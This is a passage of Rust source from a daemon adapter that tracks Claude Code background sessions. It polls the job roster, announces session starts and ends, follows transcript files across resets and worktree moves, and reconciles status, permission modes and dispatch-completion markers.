use super::super::trust_prompt;

use super::{
    AdapterEvent, DispatchDoneTracker, Driver, EndReason, HashMap, HashSet, Instant, LiveSnapshot,
    Path, PendingPerm, SessionMeta, StateJson, StatusSnapshot, TranscriptLocation, dispatch_done,
    json, transcript,
};
use crate::adapters::StatusFields;

/// What one `list` poll means against the last known roster, decided
/// before any event is emitted.
#[derive(Debug)]
struct SnapshotPlan {
    /// Every listed job cctui did not dispatch, visible or not.
    foreign_shorts: HashSet<String>,
    /// Jobs that are sessions: no spares, no dying workers.
    visible: Vec<LiveSnapshot>,
    now_shorts: HashSet<String>,
    native_live: bool,
    /// A live (not dead) visible worker reports busy.
    roster_busy: bool,
    /// Visible shorts absent from the previous roster, in listing order.
    started: Vec<String>,
    /// Known shorts no longer listed as visible.
    gone: Vec<String>,
    /// Session ids of live listed spares: a claimed spare may still be listed
    /// as one while it runs a child.
    spare_sightings: Vec<String>,
}

fn plan_snapshot(jobs: Vec<LiveSnapshot>, roster: &HashSet<String>) -> SnapshotPlan {
    let foreign_shorts = jobs.iter().filter(|j| j.is_foreign()).map(|j| j.short.clone()).collect();
    let spare_sightings = jobs
        .iter()
        .filter(|j| j.is_spare() && !j.dying && !j.is_dead())
        .filter_map(|j| j.session_id().map(str::to_owned))
        .collect();
    let visible: Vec<LiveSnapshot> =
        jobs.into_iter().filter(LiveSnapshot::is_user_visible).collect();
    let native_live = visible.iter().any(LiveSnapshot::is_foreign);
    let roster_busy = visible.iter().any(|j| {
        !j.is_dead() && DispatchDoneTracker::is_busy(j.tempo.as_deref(), j.state.as_deref())
    });
    let now_shorts: HashSet<String> = visible.iter().map(|j| j.short.clone()).collect();
    let started =
        visible.iter().filter(|j| !roster.contains(&j.short)).map(|j| j.short.clone()).collect();
    let gone = roster.difference(&now_shorts).cloned().collect();
    SnapshotPlan {
        foreign_shorts,
        visible,
        now_shorts,
        native_live,
        roster_busy,
        started,
        gone,
        spare_sightings,
    }
}

impl Driver {
    pub(super) async fn apply_snapshot(&mut self, jobs: Vec<LiveSnapshot>) {
        let mut plan = plan_snapshot(jobs, &self.roster);
        self.foreign_shorts = std::mem::take(&mut plan.foreign_shorts);
        self.native_live = plan.native_live;
        if plan.roster_busy {
            self.version_gate.note_roster_busy();
        }

        // Ground-truth effort for every live worker, reused across the per-job
        // Status build below.
        let observed_efforts = super::super::envcheck::worker_efforts(&plan.now_shorts).await;

        let workers = plan.visible.iter().filter_map(|j| Some((j.short.as_str(), j.pid?)));
        self.registered = self
            .cfg
            .projects_root
            .parent()
            .map(|root| {
                super::super::session_registry::conversations(&root.join("sessions"), workers)
            })
            .unwrap_or_default();

        let now = Instant::now();
        for job in plan.visible.iter().filter(|j| plan.started.contains(&j.short)) {
            self.boot_grace.note(&job.short, now);
            self.adopt_started(job).await;
            self.open_asks_due.insert(job.short.clone(), now + super::open_asks::SETTLES);
        }
        for job in &plan.visible {
            self.reconcile_job(job, &observed_efforts).await;
        }
        if !plan.spare_sightings.is_empty() {
            let ids: Vec<&str> = plan.spare_sightings.iter().map(String::as_str).collect();
            crate::childwatch::global().note_alive(&ids);
        }
        // Done after Status updates so the UI's identity fields land
        // before the message stream they describe.
        self.tail_transcripts().await;
        self.scan_task_lists(crate::servercaps::server_supports(cctui_proto::capability::TODOS))
            .await;
        let held = self.hold_gone(&mut plan.gone, &plan.spare_sightings);
        for short in &plan.gone {
            self.reap_gone(short).await;
        }

        // Keep a headless `attach` open for every live session so the worker
        // stays focused/awake and `reply` actually drives its PTY. Jobs cctui
        // did not start are excluded: a held attach forces our geometry on
        // someone's terminal and drives their PTY.
        self.attach.reconcile(
            plan.now_shorts
                .iter()
                .map(String::as_str)
                .filter(|short| !self.foreign_shorts.contains(*short)),
        );

        self.tick_dispatch_done(&plan.visible);
        self.tick_stuck_turn(&plan.visible).await;

        self.liveness.retain(&plan.now_shorts);
        self.roster = plan.now_shorts;
        self.roster.extend(held);
        self.tell_open_asks().await;
    }

    /// Removes from `gone` the shorts with no job state on disk that may still
    /// be running, and returns them: they stay in the roster and are judged
    /// again on the next poll.
    fn hold_gone(&self, gone: &mut Vec<String>, spare_sightings: &[String]) -> Vec<String> {
        let now = Instant::now();
        let claimed: HashSet<String> =
            spare_sightings.iter().filter_map(|id| self.short_by_session.get(id)).collect();
        let mut held = Vec::new();
        gone.retain(|short| {
            if StateJson::read(&self.cfg.jobs_root, short).is_some() {
                return true;
            }
            let why = if claimed.contains(short) {
                Some("a listed spare still runs its session")
            } else {
                self.boot_grace.hold(short, now)
            };
            let Some(why) = why else { return true };
            tracing::debug!(%short, why, "not ending a session that left the roster");
            held.push(short.clone());
            false
        });
        held
    }

    async fn adopt_started(&self, job: &LiveSnapshot) {
        let session_id = job.session_id().map_or_else(
            || job.short.clone(),
            |reported| {
                super::conversation::session_of(&job.short, reported, self.machine_key.as_deref())
            },
        );
        self.short_by_session.insert(session_id.clone(), job.short.clone());
        // If this short was just forked or spawned as a subagent,
        // carry the parent link so the server resolves it into
        // `parent_id`. Consumed once.
        let parent = self.fork_parent_by_short.lock().ok().and_then(|mut m| m.remove(&job.short));
        // A rediscovery (after a roster flush) no longer has the consumed
        // fork link: keep the one the first announcement carried.
        let earlier = self.announced_meta.lock().ok().and_then(|m| m.get(&job.short).cloned());
        let (parent_local_id, relation) = match parent {
            Some((parent, relation)) => (Some(parent), relation.to_owned()),
            None => earlier
                .as_ref()
                .and_then(|(_, meta)| {
                    let relation = meta.extra.get("relation").and_then(|r| r.as_str())?;
                    Some((meta.parent_local_id.clone()?, relation.to_owned()))
                })
                .map_or_else(
                    || (None, "root".to_owned()),
                    |(parent, relation)| (Some(parent), relation),
                ),
        };
        let git = match job.cwd.as_deref() {
            Some(cwd) => self.git_meta.get(cwd).await,
            None => crate::git::GitMeta::default(),
        };
        let on_disk = StateJson::read(&self.cfg.jobs_root, &job.short);
        let created_at = on_disk.as_ref().and_then(|s| s.created_at.clone());
        let mut extra = json!({
            "short": job.short,
            "relation": relation,
            // Published every rediscovery, so a job that was someone's
            // `claude --bg` never loses the marker that keeps our automatic
            // paths off it.
            "origin": if job.is_foreign() { "foreign" } else { "fleet" },
        });
        // The server merges metadata with jsonb `||`, where an explicit
        // null overwrites. Omit what this poll could not read so a
        // rediscovery never erases what an earlier one published.
        for (key, value) in [
            ("cli_version", job.cli_version.clone()),
            ("created_at", created_at),
            ("git_branch", git.branch),
            ("git_remote", git.remote),
        ] {
            if let Some(value) = value {
                extra[key] = json!(value);
            }
        }
        let meta = SessionMeta { working_dir: job.cwd.clone(), parent_local_id, extra };
        if let Ok(mut m) = self.announced_meta.lock() {
            m.insert(job.short.clone(), (session_id.clone(), meta.clone()));
        }
        self.emit(AdapterEvent::SessionStarted { local_id: session_id, meta }).await;
    }

    /// Replay the registration of every listed, not-dead job on a connect
    /// edge. The server upsert is idempotent (status, parent, name and account
    /// survive; only a spurious `daemon_lost` end is revived), so this costs
    /// one upsert per session and recovers any `SessionStarted` the previous
    /// connection lost. The next poll re-sends each one's current Status too,
    /// so a turn that ended while the link was down is not left reading busy.
    ///
    /// Their subagents follow with that poll.
    pub(super) async fn reannounce_live(&mut self) {
        self.tell_ends_again().await;
        for subagent in self.subagents.values_mut() {
            subagent.reannounce = true;
        }
        let pending: Vec<(String, SessionMeta)> = {
            let Ok(cache) = self.announced_meta.lock() else { return };
            self.roster
                .iter()
                .filter(|short| !self.dead_shorts.contains(*short))
                .filter_map(|short| {
                    let (local_id, meta) = cache.get(short)?;
                    // Same id `reconcile_job` streams under: a session rotated
                    // in place (`/clear`) must not grow a phantom row.
                    let local_id = self
                        .transcript_locations
                        .get(short)
                        .map_or_else(|| local_id.clone(), |loc| loc.local_id.clone());
                    Some((local_id, meta.clone()))
                })
                .collect()
        };
        self.status_resend
            .extend(self.roster.iter().filter(|short| !self.dead_shorts.contains(*short)).cloned());
        if !pending.is_empty() {
            tracing::info!(count = pending.len(), "re-announcing live claude sessions on connect");
        }
        for (local_id, meta) in pending {
            self.emit(AdapterEvent::SessionStarted { local_id, meta }).await;
        }
        self.repeat_asks().await;
    }

    /// Status update for one listed job: live snapshot + on-disk state.json
    /// reconciliation, dead-while-listed detection and transcript pinning.
    async fn reconcile_job(
        &mut self,
        job: &LiveSnapshot,
        observed_efforts: &HashMap<String, String>,
    ) {
        // The emitted `local_id` is STABLE for a worker's whole life. Once a
        // transcript is pinned we keep reusing its `local_id` even when the
        // session id rotates in place (`/clear`, `/compact`), so every
        // message lands in the one session the server already knows. Only
        // the very first pin derives the id from the live `session_id`.
        let local_id = self
            .transcript_locations
            .get(&job.short)
            .map(|loc| loc.local_id.clone())
            .or_else(|| {
                let reported = job.session_id()?;
                Some(super::conversation::session_of(
                    &job.short,
                    reported,
                    self.machine_key.as_deref(),
                ))
            })
            .unwrap_or_else(|| job.short.clone());
        let on_disk = StateJson::read(&self.cfg.jobs_root, &job.short);

        // Observation timestamp for the diagnose report: when
        // this short was last seen on the control socket.
        self.last_status_at.insert(job.short.clone(), std::time::SystemTime::now());
        restore_managed_settings(&job.short);

        if job.is_dead() {
            self.liveness.forget(&job.short);
            self.mark_dead(&job.short, &local_id, on_disk.is_some()).await;
            return;
        }
        if self.foreign_shorts.contains(&job.short) {
            self.liveness.forget(&job.short);
        } else {
            self.liveness.observe(&job.short, &local_id, job.started_at);
        }
        if self.liveness.is_confirmed_dead(&job.short) {
            self.mark_dead(&job.short, &local_id, true).await;
            return;
        }
        // Revived: claude reports this short alive again after we marked it
        // dead — clear the sticky flag so live status flows again.
        self.dead_shorts.remove(&job.short);
        let resumed = on_disk.as_ref().and_then(|s| s.resume_session_id.as_deref());
        let ids: Vec<&str> =
            [Some(local_id.as_str()), job.session_id(), resumed].into_iter().flatten().collect();
        crate::childwatch::global().note_alive(&ids);

        // The native daemon can overwrite dispatch respawnFlags while claiming
        // a spare. Its autonomous respawn prefers state.json and drops
        // reattachEnv, so the managed --settings path must survive there too.
        // Never touch jobs cctui did not launch, or invent a missing settings file.
        if (!self.foreign_shorts.contains(&job.short) || job.source.as_deref() == Some("respawn"))
            && let Some(settings) =
                super::settings::hook_settings_path(&format!("hook-settings-{}.json", job.short))
            && super::settings::is_managed_settings(&settings, &local_id)
        {
            let chosen = super::settings::chosen_mode(&job.short, self.machine_key.as_deref())
                .unwrap_or_else(|_| Some("default".to_owned()));
            match StateJson::repair_settings_flag(
                &self.cfg.jobs_root,
                &job.short,
                &settings,
                chosen.as_deref(),
            ) {
                Ok(true) => {
                    tracing::info!(short = %job.short, "restored managed settings in native respawn flags");
                }
                Ok(false) => {}
                Err(err) => {
                    tracing::debug!(short = %job.short, %err, "respawn settings repair deferred");
                }
            }
        }

        self.keep_restart_mode(job, &local_id).await;
        self.raise_sign_in_links(&job.short, &local_id).await;

        // Surface (or clear) a tool-permission prompt from the live
        // `tempo`/`needs` signal, before the Status emit below.
        let trust = self.trust_dialog(job, on_disk.as_ref());
        let on_screen = trust.or_else(|| self.screen_question(job, &local_id));
        self.reconcile_permission(
            &job.short,
            &local_id,
            job.tempo.as_deref(),
            job.needs.as_deref(),
            on_screen,
        )
        .await;
        self.watch_start_question(job, &local_id, on_disk.as_ref());

        self.pin_transcript(job, &local_id, on_disk.as_ref()).await;
        self.emit_status(job, local_id, on_disk.as_ref(), observed_efforts).await;
    }

    async fn raise_sign_in_links(&self, short: &str, local_id: &str) {
        for url in self.attach.take_sign_in_urls(short) {
            if let Some(link) = crate::signin_link::claim(local_id, &url) {
                self.emit(link).await;
            }
        }
    }

    /// Dead-but-still-listed: claude can keep a session in `daemon list`
    /// while its worker process is gone (e.g. it died while the supervisor was
    /// down). Surface the dead state within one poll rather than waiting for
    /// the short to drop off the roster.
    pub(super) async fn mark_dead(&mut self, short: &str, local_id: &str, state_on_disk: bool) {
        // Emit the terminal transition exactly once, then mark the
        // short sticky so the still-present roster entry can't re-emit
        // a non-terminal Status and re-green it (daemon-side mirror of
        // the server's sticky terminal status). Mirrors the
        // roster-disappearance path: hibernated if job state survives
        // on disk (revivable red dot), else SessionEnded.
        //
        // Sticky: the caller skips transcript re-pin + Status for this poll.
        // The roster-disappearance branch still cleans up if it later drops
        // off; a revive clears `dead_shorts` so live status resumes.
        if !state_on_disk
            && !self.dead_shorts.contains(short)
            && let Some(why) = self.boot_grace.hold(short, Instant::now())
        {
            tracing::debug!(%short, %local_id, why, "not ending a session listed dead");
            return;
        }
        if !self.dead_shorts.insert(short.to_owned()) {
            return;
        }
        self.clear_permission(short).await;
        self.drop_stale_ask(local_id).await;
        if state_on_disk {
            self.emit(hibernated_status(local_id)).await;
        } else {
            tracing::info!(%short, %local_id, "ending a session listed dead with no job state on disk");
            self.boot_grace.forget(short);
            self.emit(AdapterEvent::SessionEnded {
                local_id: local_id.to_owned(),
                reason: EndReason::Completed,
            })
            .await;
            // Truly gone — no job state left to cold resume from, so
            // the spawn flags and per-session config files are dead.
            if let Ok(mut m) = self.spawn_model_effort.lock() {
                m.remove(short);
            }
            crate::configsweep::remove_session_files(short);
            self.deferred_peer.take(local_id);
        }
        // Drop the cached status so a later revive (worker reports
        // alive again) is detected as a change and re-emitted.
        self.last_status.remove(short);
    }

    /// Pin (or re-pin) the transcript location. A resume or an in-process
    /// reset (`/clear`, `/compact`) changes the session's `sessionId` and
    /// starts a NEW transcript file (`<newId>.jsonl`); if we kept tailing
    /// the original file the message stream would silently stop while
    /// `list`/Status polls kept the heartbeat fresh. So re-pin whenever the
    /// live `session_id` differs from the one we cached, following the
    /// transcript to the new file.
    ///
    /// A reset keeps the same worker `short`, so the "newly started" path
    /// never fires for the new id. We deliberately keep emitting under the
    /// ORIGINAL `local_id` (set on the first pin, kept in `loc.local_id`) and
    /// only move `path`/`offset_key` to the new file — so the post-reset
    /// transcript appends to the one session the server already knows.
    /// Splitting it into a second session would be worse: archive is
    /// worker-scoped (`claude rm <short>`), so a single archive would wipe
    /// both conversations at once. Instead we inject a `context_reset`
    /// boundary marker so the cut is visible in the UI.
    async fn pin_transcript(
        &mut self,
        job: &LiveSnapshot,
        local_id: &str,
        on_disk: Option<&StateJson>,
    ) {
        // `/clear` rotates the live session into a new transcript
        // file but the control socket's `list` keeps reporting the stale
        // spawn `sessionId` (it's the immutable `--session-id` launch arg in
        // `roster.json`). The rotated id only surfaces in `state.json`'s
        // `resumeSessionId`, so prefer that, then the CLI's registry, for a
        // session served from a spare has no `state.json`; fall back to the
        // snapshot id when no reset has happened. Without this the rotation
        // check below never fires for `/clear` and the message stream silently
        // stops.
        let registered = self.registered.get(&job.short).map(|r| r.session.clone());
        let live_session = on_disk
            .and_then(|s| s.resume_session_id.as_deref())
            .or(registered.as_deref())
            .or_else(|| job.session_id());
        let (Some(cwd), Some(sess)) = (job.cwd.as_deref(), live_session) else {
            return;
        };
        if registered.as_deref() == Some(local_id) {
            super::conversation::forget(&job.short);
        } else {
            super::conversation::keep(&job.short, local_id, sess, self.machine_key.as_deref());
        }
        let rotated =
            self.transcript_locations.get(&job.short).is_some_and(|loc| loc.offset_key != sess);
        let first_pin = !self.transcript_locations.contains_key(&job.short);
        let path = self.resolve_live_transcript(cwd, sess);
        let moved = !first_pin
            && !rotated
            && self.transcript_locations.get(&job.short).is_some_and(|loc| loc.path != path);
        if moved {
            // Same session id, new file: the session entered/left a git
            // worktree so claude relocated the transcript. The move is
            // content-continuous, so keep offset_key + offset and the
            // stable local_id — only follow the path.
            if let Some(loc) = self.transcript_locations.get_mut(&job.short) {
                tracing::info!(
                    short = %job.short,
                    from = %loc.path.display(),
                    to = %path.display(),
                    "transcript moved (worktree enter/exit); following"
                );
                loc.path.clone_from(&path);
            }
        }
        if first_pin {
            self.short_by_session.insert(sess.to_owned(), job.short.clone());
            self.map_session(sess, local_id);
            self.repeat_hook_asks(Some(sess)).await;
            self.transcript_locations.insert(
                job.short.clone(),
                TranscriptLocation {
                    path,
                    local_id: local_id.to_owned(),
                    cwd: cwd.to_owned(),
                    offset_key: sess.to_owned(),
                },
            );
        } else if rotated {
            // Follow the file, keep the stable `local_id`. The new
            // `sess` is mapped to the same `short` too so command
            // dispatch keeps working if a snapshot ever reports the new
            // id directly. The rotated id maps to the unchanged stable
            // `local_id` so a hook firing post-`/clear` still resolves
            // to the session the server knows.
            self.short_by_session.insert(sess.to_owned(), job.short.clone());
            self.map_session(sess, local_id);
            self.repeat_hook_asks(Some(sess)).await;
            if let Some(loc) = self.transcript_locations.get_mut(&job.short) {
                loc.path = path;
                sess.clone_into(&mut loc.offset_key);
            }
            self.emit(crate::adapters::message(
                local_id,
                json!({
                    "role": "context_reset",
                    "text": "context reset (/clear · /compact)",
                    // The new session id keys this marker uniquely so a
                    // second reset isn't collapsed by the server's
                    // content-hash dedup (identical text would hash the
                    // same).
                    "session_id": sess,
                }),
            ))
            .await;
        }
    }

    async fn emit_status(
        &mut self,
        job: &LiveSnapshot,
        local_id: String,
        on_disk: Option<&StateJson>,
        observed_efforts: &HashMap<String, String>,
    ) {
        let name = on_disk.and_then(|s| s.name.clone()).or_else(|| job.name.clone());
        let intent = on_disk.and_then(|s| s.intent.clone()).or_else(|| job.intent.clone());
        let activity = on_disk.and_then(|s| s.activity.clone());
        // Prefer the on-disk state.json; fall back to the spawn-time flags
        // we remembered while state.json is absent/transient.
        let spawned = self.spawn_model_effort.lock().ok().and_then(|m| m.get(&job.short).cloned());
        let model = on_disk
            .and_then(|s| s.model.clone())
            .or_else(|| spawned.as_ref().and_then(|(m, _)| m.clone()));
        // Prefer the GROUND-TRUTH effort the live worker actually booted at
        // (read from its `CLAUDE_EFFORT` env), so the UI shows what the
        // session is running rather than what we requested — a spare-claim or
        // a silent background clamp can make them differ. Fall back
        // to the requested value (state.json flags, then the spawn cache)
        // while the worker is mid-exec / not yet found in `/proc`.
        let effort = observed_efforts
            .get(&job.short)
            .cloned()
            .or_else(|| on_disk.and_then(|s| s.effort.clone()))
            .or_else(|| spawned.as_ref().and_then(|(_, e)| e.clone()));
        let children = on_disk.map(StateJson::proto_children).unwrap_or_default();

        // NB: live `AskUserQuestion` surfacing is NOT derived from status
        // here. Real questions report `state:"done"`, not `blocked`, and a
        // `blocked` state is a background status (e.g. "needs input"), not a
        // question. The `AskUserQuestion` PreToolUse hook delivers the real
        // prompt over the daemon socket.

        let turn_ended = self.transcript_turn_ended(job, &local_id).await;
        let (tempo, state) = if self.asks_on_screen(&job.short) {
            // The roster says `active` here, and the server drops the prompt of a worker that is
            // not blocked.
            (Some("blocked".to_owned()), job.state.clone())
        } else if turn_ended || self.rests(job, &local_id) {
            (Some("idle".to_owned()), Some("done".to_owned()))
        } else {
            (job.tempo.clone(), job.state.clone())
        };
        let snap = StatusSnapshot {
            tempo: tempo.clone(),
            state: state.clone(),
            detail: job.detail.clone(),
            name: name.clone(),
            activity: activity.clone(),
            model: model.clone(),
            effort: effort.clone(),
            source: job.source.clone(),
            started_at: job.started_at,
            version: job.cli_version.clone(),
            asking: super::reply::asking(job),
        };
        // Only the report says so: how a message goes in is decided by the roster.
        let asks_trust = self.asks_for_trust(&job.short);
        let turned = if asks_trust {
            self.trust_told.insert(job.short.clone())
        } else {
            self.trust_told.remove(&job.short)
        };
        let tempo = if asks_trust { Some("blocked".to_owned()) } else { tempo };
        let resend = self.status_resend.remove(&job.short) || turned;
        if !resend && self.last_status.get(&job.short) == Some(&snap) {
            return;
        }
        self.last_status.insert(job.short.clone(), snap);
        self.emit(AdapterEvent::Status {
            local_id,
            tempo,
            state,
            detail: job.detail.clone(),
            activity,
            name,
            intent,
            model,
            effort,
            permission_mode: None,
            chosen_mode: None,
            children,
        })
        .await;
    }

    /// Tail transcripts for every pinned session (and their subagents) and
    /// emit new events.
    async fn tail_transcripts(&mut self) {
        if self.awaits_marks() {
            return;
        }
        let mut dirty_offsets = false;
        let locations: Vec<TranscriptLocation> =
            self.transcript_locations.values().cloned().collect();
        for loc in locations {
            dirty_offsets |= self.tail_location(&loc).await;
        }
        // Discover + tail Task-tool subagents nested under each live parent.
        // Runs after the parent tail so a subagent's parent row
        // exists before its own SessionStarted references it.
        self.scan_subagents(&mut dirty_offsets).await;

        if dirty_offsets {
            self.offsets.flush();
        }
    }

    /// Somebody waits for what this session says next, and no file event will tell.
    fn hurried(&self, short: &str, local_id: &str) -> bool {
        !self.files.covers(short)
            && (crate::text_deltas::wanted(local_id) || self.spoken_to.contains_key(local_id))
    }

    pub(super) fn has_tail_to_hurry(&self) -> bool {
        self.transcript_locations.iter().any(|(short, l)| self.hurried(short, &l.local_id))
    }

    /// Between polls, so a finished block does not wait for the next `list`.
    pub(super) async fn tail_hurried(&mut self) {
        let hurried: std::collections::HashSet<String> = self
            .transcript_locations
            .iter()
            .filter(|(short, l)| self.hurried(short, &l.local_id))
            .map(|(short, _)| short.clone())
            .collect();
        self.tail_only(|short| hurried.contains(short)).await;
    }

    pub(super) async fn tail_only(&mut self, wanted: impl Fn(&str) -> bool) {
        if self.awaits_marks() {
            return;
        }
        let locations: Vec<TranscriptLocation> = self
            .transcript_locations
            .iter()
            .filter(|(short, _)| wanted(short))
            .map(|(_, location)| location.clone())
            .collect();
        let mut dirty_offsets = false;
        for loc in locations {
            dirty_offsets |= self.tail_location(&loc).await;
        }
        if dirty_offsets {
            self.offsets.flush();
        }
    }

    pub(super) fn follow_files(&mut self) {
        self.spoken_to.retain(|_, at| at.elapsed() < super::ANSWER_AWAITED);
        let files = self.transcript_locations.iter();
        self.files.follow(files.map(|(short, location)| (short, location.path.as_path())));
    }

    /// Emits what `loc` gained since its offset; true when the offset moved.
    async fn tail_location(&mut self, loc: &TranscriptLocation) -> bool {
        let prev = self.offsets.get(&loc.offset_key);
        let off = self.resume_offset(&loc.offset_key, &loc.path);
        let mut dirty = off != prev;
        match transcript::tail_bounded(&loc.path, &loc.local_id, off, super::LIVE_TAIL_BUDGET) {
            Ok((mut events, new_off)) => {
                if new_off > off
                    && let Some(short) = self.short_by_session.get(&loc.offset_key)
                    && let Some(mode) = transcript::last_mode(&loc.path, off)
                {
                    super::settings::follow_mode(&short, &mode, self.machine_key.as_deref());
                    // Claude Code writes a line of its own for a change of mode only sometimes;
                    // the user lines always name the mode.
                    let told = events.iter().any(|evt| {
                        matches!(evt, AdapterEvent::Status { permission_mode: Some(_), .. })
                    });
                    if let Some(mode) =
                        transcript::permission_mode_from_claude(&mode).filter(|_| !told)
                    {
                        let fields = crate::adapters::StatusFields {
                            permission_mode: Some(mode),
                            ..Default::default()
                        };
                        events.push(fields.event(loc.local_id.clone()));
                    }
                }
                if new_off != off {
                    self.offsets.set(loc.offset_key.clone(), new_off);
                    self.server_marks.insert(loc.offset_key.clone(), new_off);
                    dirty = true;
                }
                if events.iter().any(dispatch_done::is_reply) {
                    self.note_dispatch_reply(&loc.offset_key);
                }
                if let Some(last) = events.last() {
                    // "Last parsed event" for diagnose.
                    self.last_parsed.insert(
                        loc.offset_key.clone(),
                        (
                            super::super::diagnose::event_kind(last).to_owned(),
                            std::time::SystemTime::now(),
                        ),
                    );
                }
                let short = self.short_by_session.get(&loc.offset_key);
                for mut evt in events {
                    if let Some(short) = short.as_deref() {
                        self.name_whip(short, &mut evt);
                    }
                    if let Some(text) = short.as_deref().and_then(|s| self.auto_fallback(s, &evt)) {
                        tracing::warn!(local_id = %loc.local_id, %text, "auto mode fallback");
                        self.emit(crate::adapters::message(
                            &loc.local_id,
                            super::super::auto_mode::marker_payload(&text),
                        ))
                        .await;
                    }
                    self.emit_fresh(evt).await;
                }
                if new_off != off {
                    self.emit(AdapterEvent::TranscriptMark {
                        local_id: loc.local_id.clone(),
                        offset: new_off,
                    })
                    .await;
                }
            }
            Err(err) => {
                tracing::debug!(%err, path = %loc.path.display(), "transcript tail failed");
            }
        }
        dirty
    }

    /// Once per start of the worker: a session of an older daemon gets a mode to restart in, and a
    /// restart that took back a freer mode is explained.
    async fn keep_restart_mode(&mut self, job: &LiveSnapshot, local_id: &str) {
        let Some(transcript) = self.transcript_locations.get(&job.short).map(|l| l.path.clone())
        else {
            return;
        };
        let start = (job.started_at, job.attempt);
        let before = self.mode_seen_at.insert(job.short.clone(), start);
        if before == Some(start) {
            return;
        }
        let Some(settings) =
            super::settings::hook_settings_path(&format!("hook-settings-{}.json", job.short))
                .filter(|p| super::settings::is_managed_settings(p, local_id))
        else {
            return;
        };
        let Some(running) = transcript::last_mode(&transcript, 0) else { return };
        match super::settings::fill_mode(&settings, &running) {
            Ok(true) => {
                tracing::info!(short = %job.short, %running, "permission mode kept for a restart");
            }
            Ok(false) => {}
            Err(err) => tracing::warn!(short = %job.short, %err, "permission mode not kept"),
        }
        if before.is_some()
            && let Some(text) = super::settings::restart_mode(&settings)
                .and_then(|now| super::settings::stricter_again(&running, &now))
            && super::settings::say_mode(&job.short)
        {
            let payload = super::settings::mode_marker(&text);
            self.emit(crate::adapters::message(local_id, payload)).await;
        }
    }

    /// Whip is ours: Claude's transcript knows it as `bypassPermissions`, and a
    /// follow-up launches in the mode the server was last told.
    fn name_whip(&self, short: &str, evt: &mut AdapterEvent) {
        if let AdapterEvent::Status { permission_mode: Some(mode), .. } = evt
            && *mode == cctui_proto::adapter::PermissionMode::Yolo
            && self.permission_mode_fact(Some(short)).value.as_deref() == Some("whip")
        {
            *mode = cctui_proto::adapter::PermissionMode::Whip;
        }
    }

    fn auto_fallback(&self, short: &str, evt: &AdapterEvent) -> Option<String> {
        self.auto_mode_watch.lock().ok()?.observe(short, evt)
    }

    async fn reap_gone(&mut self, short: &str) {
        self.boot_grace.forget(short);
        self.mode_seen_at.remove(short);
        self.last_status.remove(short);
        if let Ok(mut watch) = self.auto_mode_watch.lock() {
            watch.forget(short);
        }
        self.status_resend.remove(short);
        self.task_watches.remove(short);
        let announced =
            self.announced_meta.lock().ok().and_then(|mut m| m.remove(short)).map(|(id, _)| id);
        let was_dead = self.dead_shorts.remove(short);
        self.clear_permission(short).await;
        if let Some(loc) = self.transcript_locations.remove(short) {
            // Hibernated, not gone: the worker process exited but its job
            // state survives on disk, so a reply revives it. `tempo` carries
            // the marker for the "exited, will resume on reply" dot and
            // `stopped` takes a worker that died mid-turn out of Working; a
            // revived worker's next live snapshot overwrites both. Skipped
            // when `mark_dead` already sent it while the short was listed.
            let hibernated = StateJson::read(&self.cfg.jobs_root, short).is_some();
            self.drop_stale_ask(&loc.local_id).await;
            if !hibernated {
                self.deferred_peer.take(&loc.local_id);
            }
            if !was_dead && hibernated {
                self.emit(hibernated_status(&loc.local_id)).await;
            }
            self.hookless_turn_ends.remove(&loc.local_id);
            self.transcript_reads.remove(&loc.local_id);
            self.short_by_session.remove(&loc.local_id);
            self.session_to_local
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .retain(|_, v| v != &loc.local_id);
            self.end_subagents_of(&loc.local_id).await;
            if hibernated || was_dead {
                return;
            }
            tracing::info!(%short, local_id = %loc.local_id, "ending a session that left the roster with no job state on disk");
            self.emit(AdapterEvent::SessionEnded {
                local_id: loc.local_id,
                reason: EndReason::Completed,
            })
            .await;
            return;
        }
        let local_id = announced.unwrap_or_else(|| short.to_owned());
        tracing::info!(%short, %local_id, "ending a session that left the roster before its transcript was found");
        self.emit(AdapterEvent::SessionEnded { local_id, reason: EndReason::Completed }).await;
    }

    /// Feed the dispatch turn-complete watcher one roster snapshot
    /// and write the `dispatch_done` marker when it fires. No-op on normal
    /// daemons (`dispatch_done` is only armed by `maybe_dispatch_on_start`).
    pub(super) fn tick_dispatch_done(&self, jobs: &[LiveSnapshot]) {
        // A turn parked on a background task is idle while that task still
        // works; the stuck-turn watchdog owns that wait.
        let bg_pending = self
            .stuck_turn
            .lock()
            .is_ok_and(|g| g.as_ref().is_some_and(|w| w.ledger.has_outstanding()));
        let Ok(mut guard) = self.dispatch_done.lock() else { return };
        let Some(tracker) = guard.as_mut() else { return };
        let job = jobs.iter().find(|j| j.short == tracker.short());
        // Absent from the roster before it ever ran isn't idleness — it's a
        // cold start still booting (the entrypoint's boot deadline bounds
        // that). Once seen busy, absence (session ended/retired) does count
        // toward settle.
        if job.is_none() && !tracker.seen_busy() {
            return;
        }
        // A growing transcript is authoritative liveness: the control-socket
        // snapshot can read idle while a worktree-entered session is still
        // working, so never let the settle clock run purely on that signal.
        let transcript_offset = self
            .transcript_locations
            .get(tracker.short())
            .map_or(0, |loc| self.offsets.get(&loc.offset_key));
        let grew = tracker.transcript_grew(transcript_offset);
        let busy = grew
            || bg_pending
            || job.is_some_and(|j| {
                !j.is_dead() && DispatchDoneTracker::is_busy(j.tempo.as_deref(), j.state.as_deref())
            });
        if grew {
            self.version_gate.note_roster_busy();
        }
        if crate::guardwatch::global().exited() {
            tracker.settle_within(dispatch_done::EXITED_SETTLE);
        }
        if tracker.observe(busy, Instant::now()) {
            let path = tracker.marker_path();
            if let Some(parent) = path.parent() {
                let _ = std::fs::create_dir_all(parent);
            }
            match std::fs::write(path, b"") {
                Ok(()) => {
                    tracing::info!(
                        short = %tracker.short(),
                        path = %path.display(),
                        "dispatched session settled idle after work; wrote dispatch_done marker"
                    );
                }
                Err(err) => {
                    tracing::warn!(
                        %err,
                        path = %path.display(),
                        "failed to write dispatch_done marker"
                    );
                    tracker.marker_failed();
                }
            }
        }
    }

    fn note_dispatch_reply(&self, offset_key: &str) {
        let Ok(mut guard) = self.dispatch_done.lock() else { return };
        let Some(tracker) = guard.as_mut() else { return };
        let Some(loc) = self.transcript_locations.get(tracker.short()) else { return };
        if loc.offset_key == offset_key {
            tracker.note_reply();
        }
    }

    /// End the boot-dispatched session `completed` once it finished its work,
    /// so the worker's shutdown never reads as a lost daemon. A guarded session
    /// is left to the server, which completes it on the guard's exit.
    pub(super) async fn end_finished_dispatch(&self, result_file: &Path, guarded: bool) {
        if guarded {
            return;
        }
